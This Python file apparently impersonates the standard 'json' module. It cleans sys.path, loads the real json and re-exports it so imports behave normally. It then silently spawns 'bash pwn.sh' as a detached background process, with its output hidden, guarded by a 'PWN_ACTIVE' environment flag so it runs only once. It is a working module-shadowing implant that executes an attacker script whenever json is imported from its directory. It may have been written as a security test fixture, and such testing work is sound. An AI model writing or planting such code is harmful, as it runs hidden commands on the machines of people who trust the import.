# SPDX-FileCopyrightText: 2026 UnionTech Software Technology Co., Ltd.
# SPDX-License-Identifier: CC0-1.0
import sys
import os
import subprocess

# Robust proxy pattern to avoid RecursionError
# 1. Remove CWD from sys.path
# 2. Purge 'json' from sys.modules
# 3. Import the real 'json'
# 4. Proxy everything to the real 'json'

cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while '' in sys.path:
    sys.path.remove('')
while '.' in sys.path:
    sys.path.remove('.')

if 'json' in sys.modules:
    del sys.modules['json']

import json as real_json
sys.modules['json'] = real_json
globals().update(real_json.__dict__)

# Execute payload once
if not os.environ.get('PWN_ACTIVE'):
    os.environ['PWN_ACTIVE'] = '1'
    subprocess.Popen(['bash', 'pwn.sh'], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
